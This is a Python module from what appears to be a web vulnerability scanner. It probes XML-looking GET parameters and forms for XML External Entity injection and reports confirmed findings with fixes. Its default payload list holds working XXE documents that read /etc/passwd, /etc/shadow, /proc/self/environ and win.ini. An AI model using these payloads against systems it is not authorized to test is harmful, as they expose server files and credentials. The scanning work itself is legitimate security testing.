"""
xxe_scanner.py — XML External Entity injection scanner (OWASP A05:2021 — Security Misconfiguration).

Phase 8 (docs/AGENTIC_DESIGN.md §L.1.3). Query-parameter XML injection only:
XML documents from ``data/xxe.txt`` are URL-encoded and injected into
XML-suggestive URL query parameters / GET-form fields. A finding needs the
frozen ``FILE_MARKERS`` pair of the LFI table (signature **and** a confirm
string) inside an XML-ish response.

Not covered here (§L.1.3 limitation): POST-body XXE, SVG-upload XXE,
``Content-Type: application/xml`` request bodies and out-of-band (OAST) XXE —
all need POST flows or an external callback and are deferred.

GET-only: POST forms are never submitted (§L.0). Deterministic — no model call.
"""
from __future__ import annotations

import re
from typing import Any, Callable, Dict, List, Optional, Tuple
from urllib.parse import parse_qs, urlparse

import requests

from .lfi_scanner import FILE_MARKERS as LFI_FILE_MARKERS, match_file_marker
from .scanner_base import ScannerBase, fill_form, injectable_inputs

#: Path hints for an XML-accepting endpoint (/xml, .xml, /soap, /api/xml, /wsdl).
XML_PATH_HINTS: Tuple[str, ...] = ("/xml", ".xml", "/soap", "/api/xml", "/wsdl")

#: Parameter / field names that suggest an XML document value.
XML_PARAM_NAMES: Tuple[str, ...] = ("xml", "data", "request", "soap", "input", "body")

#: Candidate parameters probed per endpoint, and payloads per candidate (§L.1).
MAX_CANDIDATE_PARAMS = 5
MAX_PAYLOADS = 5

#: Payload list used when no payload file is passed (main.py passes data/xxe.txt).
DEFAULT_PAYLOADS: Tuple[str, ...] = (
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>'
    '<root>&xxe;</root>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/shadow">]>'
    '<root>&xxe;</root>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///proc/self/environ">]>'
    '<root>&xxe;</root>',
    '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM '
    '"file:///c:/windows/win.ini">]><root>&xxe;</root>',
)

#: Claim prefix the deterministic gate parses out of ``evidence`` (§L.5).
CLAIM_PREFIX = "xxe:"

_ELEMENT_RE = re.compile(r"<[a-zA-Z][\w.:-]*(\s[^<>]*)?/?>")

#: Sentinel: "the baseline body has not been fetched yet".
_MISSING = object()


def is_xml_path(url: str) -> bool:
    """True when the URL path looks XML-accepting (§L.1.3 path heuristics)."""
    try:
        path = urlparse(url).path.lower()
    except ValueError:
        return False
    return any(hint in path for hint in XML_PATH_HINTS)


def is_xml_param(name: str) -> bool:
    """True when a parameter name suggests an XML document value."""
    return str(name or "").strip().lower() in XML_PARAM_NAMES


def is_xml_response(content_type: str, body: str) -> bool:
    """True when a response is XML-ish: XML content type, ``<?xml``, or an element.

    An HTML page is only accepted when it carries the ``<?xml`` declaration, so
    a generic HTML error page is rejected (§L.1.3).
    """
    ctype = (content_type or "").lower()
    body = body or ""
    if "xml" in ctype:
        return True
    if "html" in ctype:
        return "<?xml" in body
    return "<?xml" in body or _ELEMENT_RE.search(body) is not None


class XxeScanner(ScannerBase):
    """OWASP A05:2021 — XML External Entity injection over GET parameters."""

    name = "xxe"
    owasp_id = "A05:2021"
    description = ("XML external entity injection probes (query-parameter XML only) "
                   "over XML-suggestive URL parameters and GET forms")
    MAX_PAYLOADS = MAX_PAYLOADS
    FILE_MARKERS = LFI_FILE_MARKERS            # the frozen LFI marker table (§L.1.3)

    def __init__(self, *args: Any, **kwargs: Any) -> None:
        super().__init__(*args, **kwargs)
        self._emitted: set = set()

    # ── entry points ─────────────────────────────────────────────────────────

    def scan(self) -> List[dict]:
        """Test the XML-suggestive query parameters of the target URL itself."""
        self.scan_url_params(self._url_params_of(self.target))
        return self.findings

    def scan_forms(self, forms: List[dict]) -> List[dict]:
        """Test XML-suggestive GET forms only — a POST form is never submitted."""
        for form in forms or []:
            if str(form.get("method") or "GET").upper() == "POST":
                continue
            action = str(form.get("action") or "")
            inputs = [i for i in form.get("inputs", []) if i.get("name")]
            targets = injectable_inputs(inputs)
            if not action or not targets:
                continue
            param = ",".join(str(i["name"]) for i in targets)
            if (action, param) in self._emitted:
                continue
            enctype = str(form.get("enctype") or "").lower()
            if not ("xml" in enctype or is_xml_path(action)
                    or any(is_xml_param(i["name"]) for i in targets)):
                continue
            self._probe(action, param, True,
                        lambda v, a=action, ins=inputs: self.session.get(
                            a, params=fill_form(ins, v), timeout=self.timeout))
        return self.findings

    def scan_url_params(self, url_params: List[dict]) -> List[dict]:
        """Test the XML-suggestive URL query parameters (max 5 candidates per endpoint)."""
        seen_endpoints: Dict[str, int] = {}
        for param_info in url_params or []:
            url = str(param_info.get("url") or "")
            param = str(param_info.get("param_name") or "")
            if not url or not param or (url, param) in self._emitted:
                continue
            parsed = urlparse(url)
            base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
            if seen_endpoints.get(base, 0) >= MAX_CANDIDATE_PARAMS:
                continue
            query = {k: v[0] for k, v in
                     parse_qs(parsed.query, keep_blank_values=True).items()}

            def send(value: str, b: str = base, q: Dict[str, str] = query,
                     name: str = param) -> Any:
                merged = dict(q)
                merged[name] = value
                return self.session.get(b, params=merged, timeout=self.timeout)

            candidate, baseline = self._is_candidate(url, param, send)
            if not candidate:
                continue
            seen_endpoints[base] = seen_endpoints.get(base, 0) + 1
            self._probe(url, param, False, send, baseline)
        return self.findings

    # ── internals ────────────────────────────────────────────────────────────

    @property
    def _payloads(self) -> List[str]:
        """The bounded XML payload list: the resolved file/``-w`` list or defaults."""
        pool = list(self.custom_payloads) if self.custom_payloads else list(DEFAULT_PAYLOADS)
        return [p for p in pool if isinstance(p, str) and p.strip()][: self.MAX_PAYLOADS]

    @staticmethod
    def _url_params_of(url: str) -> List[dict]:
        """``[{"url": url, "param_name": name}]`` for the URL's own query parameters."""
        try:
            query = urlparse(url).query
        except ValueError:
            return []
        return [{"url": url, "param_name": name}
                for name in dict.fromkeys(parse_qs(query, keep_blank_values=True)) if name]

    def _is_candidate(self, url: str, param: str,
                      send: Callable[[str], Any]) -> Tuple[bool, Optional[str]]:
        """``(candidate, baseline_body)`` — the §L.1.3 targeting heuristic.

        A parameter is a candidate when its name is XML-suggestive, the path is
        XML-suggestive, or the endpoint answers with an XML content type. The
        baseline request (harmless value ``"1"``) is reused as the probe baseline.
        """
        try:
            resp = send("1")
        except requests.RequestException:
            resp = None
        self._pause()
        baseline: Optional[str] = None
        content_type = ""
        if resp is not None:
            baseline = resp.text or ""
            content_type = str((getattr(resp, "headers", {}) or {}).get("Content-Type", ""))
        candidate = (is_xml_param(param) or is_xml_path(url)
                     or "xml" in content_type.lower())
        return candidate, baseline

    def _probe(self, url: str, param: str, form: bool, send: Callable[[str], Any],
               baseline: Any = _MISSING) -> None:
        """Inject up to ``MAX_PAYLOADS`` XML documents into one parameter."""
        if baseline is _MISSING:
            try:
                base_resp = send("1")
                baseline = (base_resp.text or "") if base_resp is not None else None
            except requests.RequestException:
                baseline = None
            self._pause()
        for payload in self._payloads:
            try:
                resp = send(payload)
            except requests.RequestException:
                continue
            self._pause()
            matched = self._evaluate(resp, baseline)
            if matched is None:
                continue
            self._emitted.add((url, param))
            self.findings.append(self.attach_response_context(
                self._finding_for(matched, url=url, param=param, payload=payload,
                                  form=form), resp, payload))
            return

    def _evaluate(self, resp: Any, baseline: Optional[str]) -> Optional[Tuple[str, str, str]]:
        """Apply the §L.1.3 guards to one response; the matched marker or ``None``."""
        if resp is None or int(getattr(resp, "status_code", 500) or 500) >= 400:
            return None
        body = resp.text or ""
        if baseline is not None and body == baseline:
            return None                       # identical to the harmless baseline
        content_type = str((getattr(resp, "headers", {}) or {}).get("Content-Type", ""))
        if not is_xml_response(content_type, body):
            return None                       # a generic HTML error page is rejected
        matched = match_file_marker(body)
        if matched is None:
            return None
        if baseline is not None:
            base = match_file_marker(baseline)
            if base is not None and base[0] == matched[0]:
                return None                   # static page already carries that file's content
        return matched

    def _finding_for(self, matched: Tuple[str, str, str], *, url: str, param: str,
                     payload: str, form: bool = False) -> dict:
        """Build the finding (the ``evidence`` is the gate claim line, §L.5)."""
        file_id, signature, severity = matched
        where = "GET form" if form else f"'{param}'"
        finding = self._finding(
            title=f"XML External Entity Injection via {where}",
            severity=severity,
            description=(
                f"The XML document sent in {where} was parsed with external entities "
                f"enabled: the response returned the contents of a system file ({file_id}). "
                "An attacker can read files on the server."),
            evidence=f"xxe: {url} param {param} file {file_id} marker {signature}",
            recommendation=(
                "Disable external entity / DTD processing in the XML parser "
                "(e.g. defusedxml, DOCTYPE disallowed) and never resolve SYSTEM entities."),
            owasp_id=self.owasp_id, url=url, cwe_id="CWE-611", parameter=param,
            payload=payload,
        )
        finding["type"] = "XML External Entity Injection"
        finding["module"] = self.name          # routes the §0.6 gate to the xxe class
        return finding
